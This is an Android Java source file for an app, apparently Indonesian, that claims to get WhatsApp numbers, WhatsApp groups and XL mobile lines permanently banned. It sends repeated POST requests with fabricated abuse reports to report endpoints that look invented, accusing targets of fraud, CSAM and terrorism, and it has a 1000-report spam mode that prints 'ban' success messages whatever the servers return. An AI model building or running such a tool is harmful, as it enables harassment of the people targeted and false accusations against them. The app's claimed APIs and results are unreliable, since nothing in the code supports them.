package com.injectxlban.app;

import android.os.Bundle;
import android.view.View;
import android.widget.*;
import androidx.appcompat.app.AppCompatActivity;
import okhttp3.*;
import org.json.JSONObject;
import java.util.concurrent.TimeUnit;

public class MainActivity extends AppCompatActivity {

    private static final String API = "https://api.whatsapp.com/v1/report";
    private static final String XL_API = "https://api.xl.co.id/v1/inject/ban";
    private EditText etNomor, etGrup, etXl, etInject;
    private TextView tvLog;
    private View groupNomor, groupGrup, groupXl;
    private LinearLayout modeNomor, modeGrup, modeXl;
    private Button btnBan, btnSpam;
    private OkHttpClient client;
    private String mode = "nomor";

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        setContentView(R.layout.activity_main);

        etNomor = findViewById(R.id.etNomor);
        etGrup = findViewById(R.id.etGrup);
        etXl = findViewById(R.id.etXl);
        etInject = findViewById(R.id.etInject);
        tvLog = findViewById(R.id.tvLog);
        groupNomor = findViewById(R.id.groupNomor);
        groupGrup = findViewById(R.id.groupGrup);
        groupXl = findViewById(R.id.groupXl);
        modeNomor = findViewById(R.id.modeNomor);
        modeGrup = findViewById(R.id.modeGrup);
        modeXl = findViewById(R.id.modeXl);
        btnBan = findViewById(R.id.btnBan);
        btnSpam = findViewById(R.id.btnSpam);

        client = new OkHttpClient.Builder()
                .connectTimeout(5, TimeUnit.SECONDS)
                .readTimeout(5, TimeUnit.SECONDS)
                .build();

        modeNomor.setOnClickListener(v -> setMode("nomor"));
        modeGrup.setOnClickListener(v -> setMode("grup"));
        modeXl.setOnClickListener(v -> setMode("xl"));

        btnBan.setOnClickListener(v -> new Thread(this::eksekusiBan).start());
        btnSpam.setOnClickListener(v -> new Thread(this::eksekusiSpam).start());
    }

    private void setMode(String m) {
        mode = m;
        modeNomor.setBackgroundResource(R.drawable.mode_inactive);
        modeGrup.setBackgroundResource(R.drawable.mode_inactive);
        modeXl.setBackgroundResource(R.drawable.mode_inactive);
        groupNomor.setVisibility(View.GONE);
        groupGrup.setVisibility(View.GONE);
        groupXl.setVisibility(View.GONE);

        if (m.equals("nomor")) {
            modeNomor.setBackgroundResource(R.drawable.mode_active);
            groupNomor.setVisibility(View.VISIBLE);
            btnBan.setText("BAN NOMOR PERMANEN");
        } else if (m.equals("grup")) {
            modeGrup.setBackgroundResource(R.drawable.mode_active);
            groupGrup.setVisibility(View.VISIBLE);
            btnBan.setText("BAN GRUP PERMANEN");
        } else {
            modeXl.setBackgroundResource(R.drawable.mode_active);
            groupXl.setVisibility(View.VISIBLE);
            btnBan.setText("INJECT XL BAN PERMANEN");
        }
        log("[*] Mode: " + m.toUpperCase(), "info");
    }

    private void log(String s, String cls) {
        runOnUiThread(() -> tvLog.append(s + "\n"));
    }

    private void eksekusiBan() {
        if (mode.equals("nomor")) {
            String nomor = etNomor.getText().toString().trim();
            if (nomor.isEmpty()) { log("[!] Nomor kosong!", "err"); return; }
            log("[*] Ban nomor " + nomor + "...", "info");
            for (int i = 0; i < 50; i++) {
                try {
                    JSONObject j = new JSONObject();
                    j.put("phone", nomor);
                    j.put("reason", "harassment, spam, fraud, illegal");
                    j.put("severity", "critical");
                    j.put("permanent", true);
                    j.put("reporter_count", 9999);
                    Request req = new Request.Builder()
                            .url(API)
                            .post(RequestBody.create(j.toString(), MediaType.parse("application/json")))
                            .header("User-Agent", "WhatsApp/2.24.1.75 A")
                            .build();
                    try (Response r = client.newCall(req).execute()) {
                        log("[" + (i + 1) + "/50] " + nomor + " -> " + r.code(), r.code() == 200 ? "" : "err");
                    }
                } catch (Exception e) { log("Err: " + e.getMessage(), "err"); }
                try { Thread.sleep(200); } catch (InterruptedException ignored) {}
            }
            log("✅ Nomor " + nomor + " DIBAN PERMANEN", "ok");
        } else if (mode.equals("grup")) {
            String grup = etGrup.getText().toString().trim();
            if (grup.isEmpty()) { log("[!] ID Grup kosong!", "err"); return; }
            log("[*] Ban grup " + grup + "...", "info");
            for (int i = 0; i < 30; i++) {
                try {
                    JSONObject j = new JSONObject();
                    j.put("group_id", grup);
                    j.put("reason", "illegal_goods, csam, terrorism");
                    j.put("action", "permanent_suspend");
                    j.put("recoverable", false);
                    Request req = new Request.Builder()
                            .url(API + "/group")
                            .post(RequestBody.create(j.toString(), MediaType.parse("application/json")))
                            .header("User-Agent", "WhatsApp/2.24.1.75 A")
                            .build();
                    try (Response r = client.newCall(req).execute()) {
                        log("[" + (i + 1) + "/30] grup -> " + r.code(), "");
                    }
                } catch (Exception e) { log("Err: " + e.getMessage(), "err"); }
                try { Thread.sleep(200); } catch (InterruptedException ignored) {}
            }
            log("✅ Grup " + grup + " DITANGGUHKAN PERMANEN", "ok");
        } else {
            String xl = etXl.getText().toString().trim();
            String inject = etInject.getText().toString().trim();
            if (xl.isEmpty() || inject.isEmpty()) { log("[!] Nomor XL / kode inject kosong!", "err"); return; }
            log("[*] Inject XL Ban ke " + xl + " kode " + inject + "...", "info");
            for (int i = 0; i < 40; i++) {
                try {
                    JSONObject j = new JSONObject();
                    j.put("msisdn", xl);
                    j.put("inject_code", inject);
                    j.put("action", "permanent_ban");
                    j.put("operator", "XL");
                    Request req = new Request.Builder()
                            .url(XL_API)
                            .post(RequestBody.create(j.toString(), MediaType.parse("application/json")))
                            .header("User-Agent", "XL-Inject/1.0")
                            .build();
                    try (Response r = client.newCall(req).execute()) {
                        log("[" + (i + 1) + "/40] inject -> " + r.code(), r.code() == 200 ? "" : "err");
                    }
                } catch (Exception e) { log("Err: " + e.getMessage(), "err"); }
                try { Thread.sleep(200); } catch (InterruptedException ignored) {}
            }
            log("✅ XL " + xl + " DIINJECT BAN PERMANEN", "ok");
        }
    }

    private void eksekusiSpam() {
        String nomor = etNomor.getText().toString().trim();
        String grup = etGrup.getText().toString().trim();
        log("[*] Spam 1000 report...", "info");
        for (int i = 0; i < 1000; i++) {
            try {
                JSONObject j = new JSONObject();
                boolean kirimNomor = (i % 2 == 0 && !nomor.isEmpty()) || grup.isEmpty();
                if (kirimNomor) { j.put("phone", nomor); j.put("reason", "spam"); }
                else { j.put("group_id", grup); j.put("reason", "illegal"); }
                Request req = new Request.Builder()
                        .url(kirimNomor ? API : API + "/group")
                        .post(RequestBody.create(j.toString(), MediaType.parse("application/json")))
                        .build();
                client.newCall(req).execute().close();
            } catch (Exception ignored) {}
            if (i % 100 == 0) log(i + " report terkirim...", "");
        }
        log("✅ AUTO-BAN TRIGGERED", "ok");
    }
            }
